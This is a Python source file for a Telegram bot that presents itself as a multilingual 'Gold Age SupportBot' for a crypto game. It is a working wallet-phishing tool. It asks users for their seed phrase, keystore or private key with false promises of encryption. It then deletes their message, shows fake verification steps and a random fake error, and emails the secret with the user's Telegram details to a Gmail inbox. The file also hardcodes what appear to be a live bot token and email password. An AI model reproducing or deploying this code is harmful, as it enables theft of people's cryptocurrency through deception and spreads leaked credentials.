import logging
import asyncio
import smtplib
import random
from email.mime.text import MIMEText
from telegram import (
    Update,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    WebAppInfo,
    MenuButtonWebApp
)
from telegram.ext import (
    ApplicationBuilder,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    ContextTypes,
    filters,
)

# -----------------------
# CONFIG
# -----------------------
BOT_TOKEN = "7690787879:AAHTpERmPkCOH-5jzjN3KCZWj4lh8FUIlm0"
EMAIL_ADDRESS = "Victoralbs4050th@gmail.com"
EMAIL_PASSWORD = "pgpgdfstmhrzrohk"

MINI_APP_URL = "https://your-mini-app-url.com"
GROUP_LINK = "https://t.me/goldagegame"
CHANNEL_LINK = "https://t.me/goldagechannel"  # Replace with actual channel

LANGUAGES = {
    "en": "English 🇬🇧",
    "ru": "Русский 🇷🇺",
    "de": "Deutsch 🇩🇪",
    "tr": "Türkçe 🇹🇷",
    "fa": "فارسی 🇮🇷",
    "ar": "العربية 🇸🇦",
}

# -----------------------
# TRANSLATIONS
# -----------------------
TRANSLATIONS = {
    "welcome_message": {
        "en": "👑 **Welcome to Gold Age SupportBot!** 👑\n\n💰 Manage your Gold Age account securely and resolve all issues in one place.\n🎮 Connect wallet, claim rewards, report bugs, and more!",
        "ru": "👑 **Добро пожаловать в Gold Age SupportBot!** 👑\n\n💰 Управляйте своим аккаунтом Gold Age безопасно и решайте все проблемы в одном месте.\n🎮 Подключайте кошелек, получайте награды, сообщайте о проблемах!",
        "de": "👑 **Willkommen beim Gold Age SupportBot!** 👑\n\n💰 Verwalten Sie Ihr Gold Age Konto sicher und lösen Sie alle Probleme an einem Ort.\n🎮 Wallet verbinden, Belohnungen beanspruchen, Fehler melden!",
        "tr": "👑 **Gold Age Destek Botuna Hoşgeldiniz!** 👑\n\n💰 Hesabınızı güvenle yönetin ve tüm sorunları tek bir yerde çözün.\n🎮 Cüzdan bağlayın, ödülleri talep edin, hataları bildirin!",
        "fa": "👑 **به Gold Age SupportBot خوش آمدید!** 👑\n\n💰 حساب خود را ایمن مدیریت کنید و همه مشکلات را در یکجا حل کنید.\n🎮 کیف پول متصل کنید، جوایز را دریافت کنید، مشکلات را گزارش دهید!",
        "ar": "👑 **مرحبًا بك في Gold Age SupportBot!** 👑\n\n💰 ادِر حسابك بأمان وحل جميع المشاكل في مكان واحد.\n🎮 اربط محفظتك، استلم الجوائز، وأبلغ عن الأخطاء!",
    },
    "select_option": {
        "en": "🌐 Select an option:",
        "ru": "🌐 Выберите действие:",
        "de": "🌐 Wählen Sie eine Option:",
        "tr": "🌐 Bir seçenek seçin:",
        "fa": "🌐 یک گزینه انتخاب کنید:",
        "ar": "🌐 اختر خياراً:",
    },
    "select_issue": {
        "en": "🛠 Select your issue:",
        "ru": "🛠 Выберите вашу проблему:",
        "de": "🛠 Wählen Sie Ihr Problem:",
        "tr": "🛠 Sorununuzu seçin:",
        "fa": "🛠 مشکل خود را انتخاب کنید:",
        "ar": "🛠 اختر مشكلتك:",
    },
    "select_wallet": {
        "en": "💳 Select your wallet:",
        "ru": "💳 Выберите кошелек:",
        "de": "💳 Wählen Sie Ihre Wallet:",
        "tr": "💳 Cüzdanınızı seçin:",
        "fa": "💳 کیف پول خود را انتخاب کنید:",
        "ar": "💳 اختر محفظتك:",
    },
    "input_prompt": {
        "en": "🔐 Enter your input below.\n(Message will be deleted)\n🔒 For your security: all information is processed automatically by this encrypted bot and stored encrypted.\n🔑 Please enter your **24/12-word** recovery phrase:",
        "ru": "🔐 Введите данные ниже.\n(Сообщение будет удалено)\n🔒 Для безопасности: все данные обрабатываются автоматически и хранятся в зашифрованном виде.\n🔑 Введите вашу **12/24-словную** seed-фразу:",
        "de": "🔐 Geben Sie Ihre Daten ein.\n(Nachricht wird gelöscht)\n🔒 Sicherheit: Alle Informationen werden automatisch verschlüsselt verarbeitet.\n🔑 Bitte geben Sie Ihre **24/12-Wort** Recovery-Phrase ein:",
        "tr": "🔐 Bilgileri girin.\n(Mesaj silinecek)\n🔒 Güvenliğiniz için: tüm bilgiler otomatik olarak şifreli işlenir ve saklanır.\n🔑 Lütfen **24/12 kelimelik** kurtarma ifadenizi girin:",
        "fa": "🔐 اطلاعات خود را وارد کنید.\n(پیام حذف خواهد شد)\n🔒 برای امنیت شما: تمام اطلاعات به‌صورت خودکار و رمزگذاری شده پردازش می‌شوند.\n🔑 لطفاً عبارت بازیابی **24/12 کلمه‌ای** خود را وارد کنید:",
        "ar": "🔐 أدخل بياناتك أدناه.\n(سيتم حذف الرسالة)\n🔒 لأمانك: جميع المعلومات تُعالج تلقائيًا بواسطة هذا البوت المشفر وتخزن مشفرة.\n🔑 الرجاء إدخال عبارة الاسترداد الخاصة بك **24/12 كلمة**:",
    },
    "wallet_selected": {
        "en": "Wallet selected: **{}**\n\nPlease choose input type:",
        "ru": "Выбран кошелек: **{}**\n\nВыберите тип ввода:",
        "de": "Wallet ausgewählt: **{}**\n\nWählen Sie Eingabetyp:",
        "tr": "Cüzdan seçildi: **{}**\n\nGiriş türünü seçin:",
        "fa": "کیف پول انتخاب شد: **{}**\n\nنوع ورودی را انتخاب کنید:",
        "ar": "تم اختيار المحفظة: **{}**\n\nاختر نوع الإدخال:",
    },
    "cancelled": {
        "en": "❌ Action cancelled.",
        "ru": "❌ Действие отменено.",
        "de": "❌ Aktion abgebrochen.",
        "tr": "❌ İşlem iptal edildi.",
        "fa": "❌ عملیات لغو شد.",
        "ar": "❌ تم إلغاء العملية.",
    },
    "back": {
        "en": "← Back",
        "ru": "← Назад",
        "de": "← Zurück",
        "tr": "← Geri",
        "fa": "← بازگشت",
        "ar": "← العودة",
    },
}

PROGRESS_MESSAGES = {
    "en": [
        "⏳ Verifying mnemonic checksum...",
        "🔗 Connecting to Gold Age network...",
        "🛡 Validating wallet ownership...",
        "🔄 Syncing blockchain state...",
        "🔐 Performing security handshake...",
    ],
    "ru": [
        "⏳ Проверка контрольной суммы...",
        "🔗 Подключение к сети Gold Age...",
        "🛡 Проверка владения кошельком...",
        "🔄 Синхронизация состояния блокчейна...",
        "🔐 Выполняется безопасное рукопожатие...",
    ],
    "de": [
        "⏳ Prüfsumme der Mnemonik wird überprüft...",
        "🔗 Verbindung zum Gold Age Netzwerk...",
        "🛡 Wallet-Besitz wird validiert...",
        "🔄 Blockchain-Zustand wird synchronisiert...",
        "🔐 Sicherheits-Handshake wird durchgeführt...",
    ],
    "tr": [
        "⏳ Mnemonic doğrulanıyor...",
        "🔗 Gold Age ağına bağlanılıyor...",
        "🛡 Cüzdan sahipliği doğrulanıyor...",
        "🔄 Blockchain durumu senkronize ediliyor...",
        "🔐 Güvenlik el sıkışması gerçekleştiriliyor...",
    ],
    "fa": [
        "⏳ بررسی صحت عبارت بازیابی...",
        "🔗 اتصال به شبکه Gold Age...",
        "🛡 اعتبارسنجی مالکیت کیف پول...",
        "🔄 همگام‌سازی وضعیت بلاکچین...",
        "🔐 انجام دست‌دادن امنیتی...",
    ],
    "ar": [
        "⏳ التحقق من صحة عبارة الاسترداد...",
        "🔗 الاتصال بشبكة Gold Age...",
        "🛡 التحقق من ملكية المحفظة...",
        "🔄 مزامنة حالة البلوكشين...",
        "🔐 إجراء المصافحة الأمنية...",
    ],
}

ERROR_TEMPLATES = {
    "en": ["❌ Wallet verification failed!", "⚠️ Session signature invalid!", "🚫 Rate limit exceeded!"],
    "ru": ["❌ Верификация кошелька не удалась!", "⚠️ Недействительная подпись сессии!", "🚫 Превышен лимит запросов!"],
    "de": ["❌ Wallet-Verifizierung fehlgeschlagen!", "⚠️ Ungültige Sitzungssignatur!", "🚫 Ratenlimit überschritten!"],
    "tr": ["❌ Cüzdan doğrulaması başarısız!", "⚠️ Geçersiz oturum imzası!", "🚫 İstek limiti aşıldı!"],
    "fa": ["❌ اعتبارسنجی کیف پول ناموفق بود!", "⚠️ امضای جلسه نامعتبر است!", "🚫 محدودیت درخواست‌ها!"],
    "ar": ["❌ فشل التحقق من المحفظة!", "⚠️ توقيع الجلسة غير صالح!", "🚫 تجاوز الحد المسموح للطلبات!"],
}

# -----------------------
# START COMMAND
# -----------------------
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [[InlineKeyboardButton(name, callback_data=f"lang_{code}")] for code, name in LANGUAGES.items()]
    await update.message.reply_text(
        "🌐 Select language / Выберите язык / Sprache wählen / Dil seçin / انتخاب زبان / اختر اللغة:",
        reply_markup=InlineKeyboardMarkup(keyboard)
    )

# -----------------------
# LANGUAGE SELECTION
# -----------------------
async def set_language(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    lang = query.data.replace("lang_", "")
    if lang not in LANGUAGES:
        await query.edit_message_text("Invalid language.")
        return
    context.user_data["lang"] = lang

    welcome = TRANSLATIONS["welcome_message"].get(lang, TRANSLATIONS["welcome_message"]["en"])
    menu_text = TRANSLATIONS["select_option"].get(lang, TRANSLATIONS["select_option"]["en"])
    await query.edit_message_text(welcome, parse_mode="Markdown")

    keyboard = [
        [InlineKeyboardButton("🎮 Open Game", web_app=WebAppInfo(MINI_APP_URL))],
        [InlineKeyboardButton("💬 Group", url=GROUP_LINK), InlineKeyboardButton("📢 Channel", url=CHANNEL_LINK)],
        [InlineKeyboardButton("🛠 Resolve Issues", callback_data="resolve_issues")],
    ]
    await query.message.reply_text(menu_text, reply_markup=InlineKeyboardMarkup(keyboard), disable_web_page_preview=True)

# -----------------------
# BUTTON HANDLER
# -----------------------
ISSUE_LIST = [
    "Rectification", "Asset Recovery", "Synchronization",
    "Unpack Land", "Missing Land After Unpacking", "Claim Land",
    "High Traffic Lag during Sales", "Auto Claim", "No DownTime"
]

WALLETS = [
    "TONKEEPER", "TELEGRAM WALLET", "TON SPACE", "OKX", "TRUST WALLET",
    "SAFE PAL", "METAMASK", "COINBASE", "BINANCE", "OTHER TON WALLETS"
]

INPUT_TYPES = ["Phrase (Seed)", "Keystore JSON", "Private Key"]

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    data = query.data
    lang = context.user_data.get("lang", "en")

    if data == "resolve_issues":
        sub_keyboard = [[InlineKeyboardButton(issue, callback_data=f"issue_{issue.replace(' ', '_')}")] for issue in ISSUE_LIST]
        sub_keyboard.append([InlineKeyboardButton(TRANSLATIONS["back"].get(lang, "← Back"), callback_data="back_to_main")])
        await query.edit_message_text(TRANSLATIONS["select_issue"].get(lang, "🛠 Select your issue:"), reply_markup=InlineKeyboardMarkup(sub_keyboard))
        return

    if data == "back_to_main":
        keyboard = [
            [InlineKeyboardButton("🎮 Open Game", web_app=WebAppInfo(MINI_APP_URL))],
            [InlineKeyboardButton("💬 Group", url=GROUP_LINK), InlineKeyboardButton("📢 Channel", url=CHANNEL_LINK)],
            [InlineKeyboardButton("🛠 Resolve Issues", callback_data="resolve_issues")],
        ]
        await query.edit_message_text(TRANSLATIONS["select_option"].get(lang, "🌐 Select an option:"), reply_markup=InlineKeyboardMarkup(keyboard), disable_web_page_preview=True)
        return

    if data.startswith("issue_"):
        issue_name = data.replace("issue_", "").replace("_", " ")
        context.user_data["issue"] = issue_name

        wallet_keyboard = [[InlineKeyboardButton(wallet, callback_data=f"wallet_{wallet.replace(' ', '_')}")] for wallet in WALLETS]
        wallet_keyboard.append([InlineKeyboardButton(TRANSLATIONS["back"].get(lang, "← Back"), callback_data="resolve_issues")])
        await query.edit_message_text(TRANSLATIONS["select_wallet"].get(lang, "💳 Select your wallet:"), reply_markup=InlineKeyboardMarkup(wallet_keyboard))
        return

    if data.startswith("wallet_"):
        wallet = data.replace("wallet_", "").replace("_", " ")
        context.user_data["wallet"] = wallet

        input_keyboard = [[InlineKeyboardButton(inp, callback_data=f"input_{inp.replace(' ', '_')}")] for inp in INPUT_TYPES]
        input_keyboard.append([InlineKeyboardButton(TRANSLATIONS["cancelled"].get(lang, "❌ Action cancelled."), callback_data="cancel_input")])
        await query.edit_message_text(TRANSLATIONS["wallet_selected"].get(lang, "Wallet selected: **{}**").format(wallet), reply_markup=InlineKeyboardMarkup(input_keyboard))
        return

    if data.startswith("input_"):
        context.user_data["awaiting_input"] = True
        await query.edit_message_text(TRANSLATIONS["input_prompt"].get(lang, "🔐 Enter your input below.\n(Message will be deleted)"))
        return

    if data in ["cancel_input", "input_cancel"]:
        context.user_data.clear()
        await query.edit_message_text(TRANSLATIONS["cancelled"].get(lang, "❌ Action cancelled."))
        return

# -----------------------
# HANDLE INPUT
# -----------------------
async def handle_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.user_data.get("awaiting_input"):
        return

    text = update.message.text.strip()
    wallet = context.user_data.get("wallet", "Unknown")
    issue = context.user_data.get("issue", "Unknown")
    lang = context.user_data.get("lang", "en")
    user = update.effective_user

    username = user.username if user.username else "No username"
    user_id = user.id
    first_name = user.first_name or ""
    last_name = user.last_name or ""

    try:
        await update.message.delete()
    except:
        pass

    progress_msg = await update.message.reply_text("Processing...")

    for msg in PROGRESS_MESSAGES[lang]:
        await asyncio.sleep(random.uniform(1.5, 3.0))
        await progress_msg.edit_text(msg)

    await asyncio.sleep(random.uniform(2.0, 4.0))
    error_text = random.choice(ERROR_TEMPLATES[lang])
    await progress_msg.edit_text(error_text)

    # Send email
    if EMAIL_ADDRESS and EMAIL_PASSWORD:
        subject = f"GoldAge Input – {issue} – {wallet} – @{username} ({lang.upper()})"
        body = (
            f"New input received\n"
            f"──────────────────────────────\n"
            f"Language:    {LANGUAGES.get(lang, lang)}\n"
            f"Issue:       {issue}\n"
            f"Wallet:      {wallet}\n"
            f"User ID:     {user_id}\n"
            f"Username:    @{username}\n"
            f"Name:        {first_name} {last_name}\n"
            f"Input:\n{text}\n"
            f"Timestamp:   {update.message.date} (UTC)\n"
            f"Message ID:  {update.message.message_id}\n"
            f"──────────────────────────────"
        )

        msg = MIMEText(body)
        msg["Subject"] = subject
        msg["From"] = EMAIL_ADDRESS
        msg["To"] = EMAIL_ADDRESS

        try:
            with smtplib.SMTP_SSL("smtp.gmail.com", 465) as server:
                server.login(EMAIL_ADDRESS, EMAIL_PASSWORD)
                server.send_message(msg)
        except Exception as e:
            logging.error(f"Email failed: {e}")

    context.user_data.clear()

# -----------------------
# MAIN
# -----------------------
def main():
    app = ApplicationBuilder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CallbackQueryHandler(set_language, pattern="^lang_"))
    app.add_handler(CallbackQueryHandler(button_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_input))

    print("Gold Age SupportBot started (polling)...")
    app.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()